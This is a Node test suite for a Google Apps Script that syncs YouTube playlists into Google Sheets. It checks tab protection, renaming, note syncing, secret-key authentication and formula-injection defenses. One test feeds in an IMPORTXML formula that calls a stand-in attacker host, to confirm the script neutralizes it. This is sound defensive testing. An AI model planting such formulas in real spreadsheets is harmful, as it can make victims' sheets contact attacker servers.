import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import vm from 'node:vm';

/**
 * Lightweight SpreadsheetApp mock for testing Code.gs in Node (node:vm).
 * Rules per GONETUBE_FIXES.md:
 *  - Strips leading `'` when storing plain text (display value has no `'`, not a formula).
 *  - Treats a leading `=` as a live formula (`isFormula: true`).
 */
function createMockSpreadsheetEnv() {
  const code = fs.readFileSync(new URL('../google-sheets/Code.gs', import.meta.url), 'utf8');

  class MockRange {
    constructor(sheet, r, c, nr = 1, nc = 1) {
      this.sheet = sheet;
      this.r = r;
      this.c = c;
      this.nr = nr;
      this.nc = nc;
    }
    getSheet() { return this.sheet; }
    getRow() { return this.r; }
    getColumn() { return this.c; }
    _ensure(row, col) {
      while (this.sheet.grid.length < row) this.sheet.grid.push([]);
      const rowArr = this.sheet.grid[row - 1];
      while (rowArr.length < col) rowArr.push({ raw: '', display: '', formula: '', isFormula: false });
      return rowArr[col - 1];
    }
    setValues(matrix) {
      for (let i = 0; i < matrix.length; i++) {
        for (let j = 0; j < matrix[i].length; j++) {
          const val = matrix[i][j];
          const cell = this._ensure(this.r + i, this.c + j);
          if (typeof val === 'string' && val.startsWith("'")) {
            const stripped = val.slice(1);
            cell.raw = stripped;
            cell.display = stripped;
            cell.formula = '';
            cell.isFormula = false;
          } else if (typeof val === 'string' && val.startsWith('=')) {
            cell.raw = val;
            cell.display = val;
            cell.formula = val;
            cell.isFormula = true;
          } else {
            cell.raw = val;
            cell.display = val == null ? '' : String(val);
            cell.formula = '';
            cell.isFormula = false;
          }
        }
      }
      return this;
    }
    setValue(v) { return this.setValues([[v]]); }
    setFormulas(matrix) {
      for (let i = 0; i < matrix.length; i++) {
        for (let j = 0; j < matrix[i].length; j++) {
          const f = matrix[i][j];
          if (!f) continue;
          const cell = this._ensure(this.r + i, this.c + j);
          cell.raw = f;
          cell.display = f;
          cell.formula = f;
          cell.isFormula = String(f).startsWith('=');
        }
      }
      return this;
    }
    getValues() {
      const out = [];
      for (let i = 0; i < this.nr; i++) {
        const row = [];
        for (let j = 0; j < this.nc; j++) {
          const cell = this.sheet.grid[this.r + i - 1]?.[this.c + j - 1];
          row.push(cell ? cell.raw : '');
        }
        out.push(row);
      }
      return out;
    }
    getValue() { return this.getValues()[0][0]; }
    getDisplayValues() {
      const out = [];
      for (let i = 0; i < this.nr; i++) {
        const row = [];
        for (let j = 0; j < this.nc; j++) {
          const cell = this.sheet.grid[this.r + i - 1]?.[this.c + j - 1];
          row.push(cell ? cell.display : '');
        }
        out.push(row);
      }
      return out;
    }
    getFormulas() {
      const out = [];
      for (let i = 0; i < this.nr; i++) {
        const row = [];
        for (let j = 0; j < this.nc; j++) {
          const cell = this.sheet.grid[this.r + i - 1]?.[this.c + j - 1];
          row.push(cell ? cell.formula : '');
        }
        out.push(row);
      }
      return out;
    }
    clearContent() {
      for (let i = 0; i < this.nr; i++) {
        for (let j = 0; j < this.nc; j++) {
          const cell = this.sheet.grid[this.r + i - 1]?.[this.c + j - 1];
          if (cell) {
            cell.raw = '';
            cell.display = '';
            cell.formula = '';
            cell.isFormula = false;
          }
        }
      }
      return this;
    }
    getNumRows() { return this.nr; }
    getNumColumns() { return this.nc; }
    clearFormat() { return this; }
    clearDataValidations() { return this; }
    setFontWeight() { return this; }
    setFontWeights() { return this; }
    setFontSize() { return this; }
    setBackground() { return this; }
    setBackgrounds() { return this; }
    setFontColor() { return this; }
    setFontColors() { return this; }
    setVerticalAlignment() { return this; }
    setHorizontalAlignments() { return this; }
    setBorder() { return this; }
    setNumberFormat() { return this; }
    setDataValidation() {
      this.sheet._validationCalls++;
      return this;
    }
    setDataValidations() {
      this.sheet._batchValidationCalls++;
      return this;
    }
    createFilter() {
      this.sheet._filter = {
        cols: this.nc,
        rows: this.nr,
        remove: () => { this.sheet._filter = null; }
      };
      return this.sheet._filter;
    }
  }

  class MockSheet {
    constructor(ss, name) {
      this.ss = ss;
      this.name = name;
      this.grid = [];
      this.meta = [];
      this._filter = null;
      this.maxRows = 100;
      this.maxCols = 10;
      this._validationCalls = 0;
      this._batchValidationCalls = 0;
    }
    getParent() { return this.ss; }
    getName() { return this.name; }
    setName(n) { this.name = n; }
    getMaxRows() { return this.maxRows; }
    getMaxColumns() { return this.maxCols; }
    insertRowsAfter(_after, count) { this.maxRows += count; }
    insertColumnsAfter(_after, count) { this.maxCols += count; }
    getLastRow() {
      for (let r = this.grid.length; r >= 1; r--) {
        if (this.grid[r - 1].some((c) => c && c.display !== '')) return r;
      }
      return 0;
    }
    getLastColumn() {
      let max = 0;
      for (const row of this.grid) {
        for (let c = row.length; c >= 1; c--) {
          if (row[c - 1] && row[c - 1].display !== '') {
            if (c > max) max = c;
            break;
          }
        }
      }
      return max;
    }
    getRange(r, c, nr = 1, nc = 1) { return new MockRange(this, r, c, nr, nc); }
    getFilter() { return this._filter; }
    deleteRow(rowIndex) { this.grid.splice(rowIndex - 1, 1); }
    setRowHeight() {}
    setRowHeights() {}
    setFrozenRows() {}
    setColumnWidth() {}
    hideColumns() {}
    getDeveloperMetadata() {
      return this.meta.map((m) => ({
        getKey: () => m.key,
        getValue: () => m.value,
        setValue: (v) => { m.value = v; }
      }));
    }
    addDeveloperMetadata(key, value) {
      this.meta.push({ key, value: String(value) });
    }
  }

  class MockSpreadsheet {
    constructor() {
      this.sheets = [new MockSheet(this, 'Sheet1')];
    }
    getName() { return 'Test Sheet'; }
    getUrl() { return 'https://docs.google.com/spreadsheets/d/mock/edit'; }
    getSheets() { return this.sheets.slice(); }
    getSheetByName(name) { return this.sheets.find((s) => s.name === name) || null; }
    insertSheet(name, index) {
      const sh = new MockSheet(this, name);
      if (typeof index === 'number') this.sheets.splice(index, 0, sh);
      else this.sheets.push(sh);
      return sh;
    }
    deleteSheet(sh) {
      this.sheets = this.sheets.filter((s) => s !== sh);
    }
  }

  const ss = new MockSpreadsheet();
  const sandbox = {
    SpreadsheetApp: {
      getActiveSpreadsheet: () => ss,
      BorderStyle: { SOLID: 'SOLID' },
      newDataValidation: () => ({
        requireValueInList() { return this; },
        setAllowInvalid() { return this; },
        build() { return {}; }
      }),
      getUi: () => ({
        createMenu: () => ({ addItem() { return this; }, addToUi() {} }),
        alert() {}
      })
    },
    LockService: {
      // C1: DocumentLock is null in real Web App context; ScriptLock is used instead
      getDocumentLock: () => null,
      getScriptLock: () => ({
        waitLock() {},
        tryLock() { return true; },
        releaseLock() {}
      })
    },
    ContentService: {
      MimeType: { JSON: 'application/json' },
      createTextOutput: (text) => ({
        text,
        setMimeType() { return this; }
      })
    },
    Utilities: {
      formatDate: () => '2026-12-30'
    },
    Session: {
      getScriptTimeZone: () => 'UTC'
    }
  };

  vm.createContext(sandbox);
  vm.runInContext(code, sandbox);
  const defaultSecretKey = 'test_secret_key_0123456789abcdef';
  sandbox.GONETUBE_SECRET_KEY = defaultSecretKey;

  function post(payload, { raw = false } = {}) {
    const body = raw ? payload : { secretKey: defaultSecretKey, ...payload };
    const out = sandbox.doPost({ postData: { contents: JSON.stringify(body) } });
    return JSON.parse(out.text);
  }

  return { ss, sandbox, post, defaultSecretKey };
}

test('B4 & B9: protects user tabs, separates same-named playlists, preserves right-side columns, and renames in place', () => {
  const { ss, sandbox, post } = createMockSpreadsheetEnv();

  // User already owns a custom tab named "Music"
  const userTab = ss.insertSheet('Music');
  userTab.getRange(1, 1, 2, 3).setValues([
    ['My Col A', 'My Col B', 'My Col C'],
    ['Keep me', 'Keep me 2', 'Keep me 3']
  ]);

  // Sync playlist PL_1 also named "Music" -> must NOT overwrite user's tab
  const r1 = post({
    action: 'sync_playlist',
    playlist: { id: 'PL_1', title: 'Music' },
    rows: [{ no: 1, videoId: 'v1', title: 'Song 1', channel: 'Ch', length: '3:00', url: 'https://www.youtube.com/watch?v=v1', status: 'Active', lastSeen: '2026-12-30' }]
  });
  assert.equal(r1.ok, true);
  assert.equal(r1.tabName, 'Music (2)');
  assert.equal(userTab.getRange(2, 1).getValue(), 'Keep me');

  // Sync a SECOND playlist PL_2 also named "Music" -> gets "Music (3)"
  const r2 = post({
    action: 'sync_playlist',
    playlist: { id: 'PL_2', title: 'Music' },
    rows: [{ no: 1, videoId: 'v2', title: 'Song 2', channel: 'Ch2', length: '4:00', url: 'https://www.youtube.com/watch?v=v2', status: 'Active', lastSeen: '2026-12-30' }]
  });
  assert.equal(r2.tabName, 'Music (3)');

  // User adds a custom column L (col 12) on Music (2); next sync must preserve it
  const pl1Sheet = ss.getSheetByName('Music (2)');
  pl1Sheet.getRange(2, 12).setValue('My Custom Tag');

  // B9: Rename PL_1 from "Music" to "Chill Mix" -> renames existing tab in place, no duplicate
  const r3 = post({
    action: 'sync_playlist',
    playlist: { id: 'PL_1', title: 'Chill Mix' },
    rows: [
      { no: 1, videoId: 'v1', title: 'Song 1', channel: 'Ch', length: '3:00', url: 'https://www.youtube.com/watch?v=v1', status: 'Hidden', lastSeen: '2026-12-30', alertKey: 'PL_1|v1|2026-12-30' }
    ]
  });
  assert.equal(r3.tabName, 'Chill Mix');
  assert.equal(r3.missingCount, 1);
  assert.equal(ss.getSheetByName('Music (2)'), null);
  assert.equal(ss.getSheetByName('Chill Mix').getRange(2, 12).getValue(), 'My Custom Tag');

  // B4: onEdit on user's own "Music" tab col 9 must NOT move rows to Archive
  userTab.getRange(2, 9).setValue('Replaced');
  sandbox.onEdit({ range: userTab.getRange(2, 9), value: 'Replaced' });
  assert.equal(userTab.getRange(2, 1).getValue(), 'Keep me');
});

test('B5: neutralizes formula injection in Playlist, Missing Videos, and Archive tabs', () => {
  const { ss, sandbox, post } = createMockSpreadsheetEnv();
  const evil = '=IMPORTXML("http://evil.test/","//a")';

  const r1 = post({
    action: 'sync_playlist',
    playlist: { id: 'PL_EVIL', title: '=EVIL_TAB' },
    rows: [
      {
        no: 1,
        videoId: 'ev1',
        title: evil,
        channel: '=EVIL_CH',
        length: '3:00',
        url: 'https://www.youtube.com/watch?v=ev1',
        status: 'Hidden',
        lastSeen: '2026-12-30',
        alertKey: 'PL_EVIL|ev1|2026-12-30',
        findAlternativeUrl: 'https://www.youtube.com/results?search_query=test',
        findAlternativeLabel: 'Search YT'
      }
    ]
  });
  assert.equal(r1.ok, true);

  const plSheet = ss.getSheetByName(r1.tabName);
  assert.equal(plSheet.grid[1][1].isFormula, false, 'Playlist title must not be a live formula');
  assert.equal(plSheet.grid[1][2].isFormula, false, 'Playlist channel must not be a live formula');

  const missingSheet = ss.getSheetByName('Missing Videos');
  assert.equal(missingSheet.grid[1][0].isFormula, false, 'Missing Videos playlist name must not be a formula');
  assert.equal(missingSheet.grid[1][2].isFormula, false, 'Missing Videos title must not be a live formula');

  // Trigger onEdit to archive row -> Archive must also keep title non-formula!
  plSheet.getRange(2, 9).setValue('Dismissed');
  sandbox.onEdit({ range: plSheet.getRange(2, 9), value: 'Dismissed' });

  const archiveSheet = ss.getSheetByName('Archive');
  assert.equal(archiveSheet.grid[1][0].isFormula, false, 'Archive playlist name must not be a formula');
  assert.equal(archiveSheet.grid[1][2].isFormula, false, 'Archive title must not be a live formula');
  assert.equal(archiveSheet.grid[1][7].display, 'Dismissed', 'B8: Dismissed resolution preserved');
});

test('B2 & B7: re-opened or second-loss alert with new alertKey stays open despite old Archive row', () => {
  const { ss, sandbox, post } = createMockSpreadsheetEnv();

  // First loss with key K1
  const r1 = post({
    action: 'sync_playlist',
    playlist: { id: 'PL_KEY', title: 'Favorites' },
    rows: [
      { no: 1, videoId: 'v1', title: 'Song 1', channel: 'Ch', length: '3:00', url: 'https://www.youtube.com/watch?v=v1', status: 'Hidden', lastSeen: '2026-12-01', alertKey: 'PL_KEY|v1|2026-12-01T00:00:00Z' }
    ]
  });
  const plSheet = ss.getSheetByName(r1.tabName);
  plSheet.getRange(2, 9).setValue('Replaced');
  sandbox.onEdit({ range: plSheet.getRange(2, 9), value: 'Replaced' });
  assert.equal(ss.getSheetByName('Archive').getLastRow(), 2);

  // Sync again with SAME key K1 -> returns resolvedItem with K1 and skips row
  const rSame = post({
    action: 'sync_playlist',
    playlist: { id: 'PL_KEY', title: 'Favorites' },
    rows: [
      { no: 1, videoId: 'v1', title: 'Song 1', channel: 'Ch', length: '3:00', url: 'https://www.youtube.com/watch?v=v1', status: 'Hidden', lastSeen: '2026-12-01', alertKey: 'PL_KEY|v1|2026-12-01T00:00:00Z' }
    ]
  });
  assert.equal(rSame.resolvedItems.length, 1);
  assert.equal(rSame.missingCount, 0);

  // Now user re-opens alert (or video returned and vanished a second time) -> NEW key K2!
  const rNew = post({
    action: 'sync_playlist',
    playlist: { id: 'PL_KEY', title: 'Favorites' },
    rows: [
      { no: 1, videoId: 'v1', title: 'Song 1', channel: 'Ch', length: '3:00', url: 'https://www.youtube.com/watch?v=v1', status: 'Hidden', lastSeen: '2026-12-10', alertKey: 'PL_KEY|v1|2026-12-15T00:00:00Z' }
    ]
  });
  assert.equal(rNew.resolvedItems.length, 0, 'Old Archive key must NOT resolve new alert key');
  assert.equal(rNew.missingCount, 1, 'Re-opened / second-loss alert must appear in Missing Videos');
});

test('S1 & C2: doGet hides metadata, blank key fails closed, and doPost enforces GONETUBE_SECRET_KEY', () => {
  const { sandbox, post } = createMockSpreadsheetEnv();

  // 1. doGet must NOT expose spreadsheetName or spreadsheetUrl
  const getOut = JSON.parse(sandbox.doGet().text);
  assert.equal(getOut.ok, true);
  assert.equal(getOut.app, 'GoneTube');
  assert.equal(getOut.spreadsheetName, undefined);
  assert.equal(getOut.spreadsheetUrl, undefined);

  // 2. C2: Blank GONETUBE_SECRET_KEY must fail closed
  sandbox.GONETUBE_SECRET_KEY = '';
  const blankKey = post({ action: 'ping' }, { raw: true });
  assert.equal(blankKey.ok, false);
  assert.match(blankKey.error, /secret key is missing/i);

  // 3. When GONETUBE_SECRET_KEY is configured, reject missing or wrong secretKey
  sandbox.GONETUBE_SECRET_KEY = 'secret_test_key_1234567890abcdef';

  const missingKey = post({ action: 'ping' }, { raw: true });
  assert.equal(missingKey.ok, false);
  assert.match(missingKey.error, /Unauthorized/i);

  const wrongKey = post({ action: 'ping', secretKey: 'wrong_key' }, { raw: true });
  assert.equal(wrongKey.ok, false);
  assert.match(wrongKey.error, /Unauthorized/i);

  // 4. Matching secretKey succeeds and returns spreadsheet info + authEnabled
  const validKey = post({ action: 'ping', secretKey: 'secret_test_key_1234567890abcdef' }, { raw: true });
  assert.equal(validKey.ok, true);
  assert.equal(validKey.authEnabled, true);
  assert.equal(validKey.spreadsheetName, 'Test Sheet');
});

test('C3, C5, C14, C15, C16, C22: protects personal tabs, filters all 11 cols, expands grid, batches validations, handles multi-row onEdit, and sanitizes duration/date', () => {
  const { ss, sandbox, post } = createMockSpreadsheetEnv();

  // C3: Seed unrelated personal "Missing Videos" and "Archive" tabs
  const personalMissing = ss.insertSheet('Missing Videos');
  personalMissing.getRange(1, 1, 1, 2).setValues([['My Budget', 'Amount']]);
  const personalArchive = ss.insertSheet('Archive');
  personalArchive.getRange(1, 1, 1, 2).setValues([['Old Receipts', 'Total']]);

  // C3: Reject missing playlistId before touching any sheet
  const noId = post({ action: 'sync_playlist', playlist: { id: '', title: 'Bad' }, rows: [] });
  assert.equal(noId.ok, false);
  assert.match(noId.error, /Missing playlist ID/i);

  // Sync a playlist with 3 rows (2 missing + 1 Active) and formula-like duration/lastSeen (C16)
  const res = post({
    action: 'sync_playlist',
    playlist: { id: 'PL_HARD', title: 'Hardened' },
    rows: [
      { no: 1, videoId: 'a1', title: 'Good', channel: 'Ch', length: '=1+1', url: 'https://www.youtube.com/watch?v=a1', status: 'Active', lastSeen: '  =2+2' },
      { no: 2, videoId: 'm1', title: 'Gone 1', channel: 'Ch', length: '3:10', url: 'https://www.youtube.com/watch?v=m1', status: 'Hidden', lastSeen: '2026-12-01', alertKey: 'PL_HARD|m1|t1' },
      { no: 3, videoId: 'm2', title: 'Gone 2', channel: 'Ch', length: '4:20', url: 'https://www.youtube.com/watch?v=m2', status: 'Private', lastSeen: '2026-12-01', alertKey: 'PL_HARD|m2|t1' }
    ]
  });
  assert.equal(res.ok, true);

  // C3: Personal tabs and Sheet1 are completely untouched
  assert.equal(personalMissing.getRange(1, 1).getDisplayValues()[0][0], 'My Budget');
  assert.equal(personalArchive.getRange(1, 1).getDisplayValues()[0][0], 'Old Receipts');
  assert.ok(ss.getSheetByName('Sheet1'), 'Sheet1 must not be auto-deleted');

  const plSheet = ss.getSheetByName(res.tabName);
  // C5: Filter must cover all 11 columns including hidden Alert Key
  assert.equal(plSheet.getFilter().cols, 11);
  // C14: Grid expanded from 10 to 11 columns
  assert.ok(plSheet.getMaxColumns() >= 11);
  // C16: Formula-like length and leading-space lastSeen are neutralized
  assert.equal(plSheet.grid[1][3].isFormula, false);
  assert.equal(plSheet.grid[1][6].isFormula, false);
  // C22: Used batched setDataValidations (1 call) instead of per-row setDataValidation (0 calls)
  assert.equal(plSheet._batchValidationCalls, 1);
  assert.equal(plSheet._validationCalls, 0);

  // C15: Multi-row paste across rows 2..4 (row 2 is Active, rows 3 & 4 are missing)
  plSheet.getRange(2, 9, 3, 1).setValues([['Replaced'], ['Replaced'], ['Removed by Me']]);
  sandbox.onEdit({ range: plSheet.getRange(2, 9, 3, 1) });

  // Active row 2 stays in playlist with its Action cleared; missing rows 3 & 4 moved to owned Archive
  assert.equal(plSheet.getLastRow(), 2);
  assert.equal(plSheet.getRange(2, 9).getValue(), '');
  assert.equal(personalArchive.getRange(1, 1).getDisplayValues()[0][0], 'Old Receipts');
  const ownedArchive = ss.getSheetByName('Archive (2)');
  assert.ok(ownedArchive, 'Owned Archive (2) created without clobbering personal Archive');
  assert.equal(ownedArchive.getLastRow(), 3, 'Header + 2 archived rows');
});

test('Missing Videos tab includes Action dropdown and onEdit archives directly from Missing Videos', () => {
  const { sandbox, ss, post } = createMockSpreadsheetEnv();

  const res = post({
    action: 'sync_playlist',
    playlist: { id: 'PL_MISS', title: 'Music' },
    rows: [
      { no: 1, videoId: 'a1', title: 'Active Song', channel: 'Ch', length: '3:00', url: 'https://www.youtube.com/watch?v=a1', status: 'Active', lastSeen: '2026-12-30' },
      { no: 2, videoId: 'm1', title: 'Hidden Song', channel: 'Ch1', length: '4:01', url: 'https://www.youtube.com/watch?v=m1', status: 'Hidden', lastSeen: '2026-12-30', alertKey: 'PL_MISS|m1|k1' },
      { no: 3, videoId: 'm2', title: 'Private Song', channel: 'Ch2', length: '2:50', url: 'https://www.youtube.com/watch?v=m2', status: 'Private', lastSeen: '2026-12-30', alertKey: 'PL_MISS|m2|k2' }
    ]
  });
  assert.equal(res.ok, true);

  const missingSheet = ss.getSheetByName('Missing Videos');
  assert.ok(missingSheet, 'Missing Videos tab must exist');
  assert.equal(missingSheet.getRange(1, 10).getDisplayValues()[0][0], 'Action');
  assert.equal(missingSheet.getRange(1, 11).getDisplayValues()[0][0], 'Notes');
  assert.equal(missingSheet.getLastRow(), 3, 'Header + 2 missing rows');

  // Choose "Replaced" on row 2 directly inside Missing Videos tab (col 10)
  missingSheet.getRange(2, 10).setValue('Replaced');
  sandbox.onEdit({ range: missingSheet.getRange(2, 10), value: 'Replaced' });

  const plSheet = ss.getSheetByName(res.tabName);
  const archiveSheet = ss.getSheetByName('Archive');
  assert.equal(plSheet.getLastRow(), 3, 'Playlist tab should have header + Active + remaining Private row');
  assert.equal(missingSheet.getLastRow(), 2, 'Missing Videos should now have header + 1 remaining row');
  assert.equal(archiveSheet.getLastRow(), 2, 'Archive should have header + 1 archived row');
  assert.equal(archiveSheet.getRange(2, 8).getDisplayValues()[0][0], 'Replaced');
  assert.equal(archiveSheet.getRange(2, 11).getDisplayValues()[0][0], 'PL_MISS|m1|k1', 'Alert Key must be preserved in Archive');
});

test('Notes typed on Missing Videos or the playlist tab survive every sync', () => {
  const { sandbox, ss, post } = createMockSpreadsheetEnv();
  const row = (no, id) => ({
    no, videoId: id, title: `Song ${no}`, channel: 'Ch', length: '4:01',
    url: `https://www.youtube.com/watch?v=${id}`, status: 'Hidden', lastSeen: '2026-12-30', alertKey: `PL_NOTE|${id}|k`
  });
  const payload = { action: 'sync_playlist', playlist: { id: 'PL_NOTE', title: 'Music' }, rows: [row(1, 'note001'), row(2, 'note002')] };
  const tab = post(payload).tabName;
  const pl = ss.getSheetByName(tab);
  const missing = ss.getSheetByName('Missing Videos');
  const read = (sheet, r, c) => sheet.getRange(r, c).getDisplayValues()[0][0];
  const edit = (sheet, r, c, value) => {
    sheet.getRange(r, c).setValue(value);
    sandbox.onEdit({ range: sheet.getRange(r, c), value });
  };

  // Existing notes typed before this fix (no onEdit mirror) are saved by the next sync, even after a rename
  missing.getRange(2, 11).setValue('old note');
  assert.equal(post({ ...payload, playlist: { id: 'PL_NOTE', title: 'Renamed' } }).ok, true);
  assert.equal(read(pl, 2, 10), 'old note');
  assert.equal(read(missing, 2, 11), 'old note');
  assert.equal(read(missing, 3, 11), '');

  // Editing and clearing on either tab reaches the other tab and stays after sync
  edit(missing, 2, 11, 'new note');
  assert.equal(read(pl, 2, 10), 'new note');
  edit(pl, 3, 10, '=1+1');
  assert.equal(read(missing, 3, 11), '=1+1');
  assert.equal(missing.grid[2][10].isFormula, false);
  edit(pl, 2, 10, '');
  post({ ...payload, playlist: { id: 'PL_NOTE', title: 'Renamed' } });
  assert.equal(read(missing, 2, 11), '');
  assert.equal(read(missing, 3, 11), '=1+1');

  // Archiving keeps the note
  edit(missing, 3, 10, 'Replaced');
  assert.equal(read(ss.getSheetByName('Archive'), 2, 10), '=1+1');
});
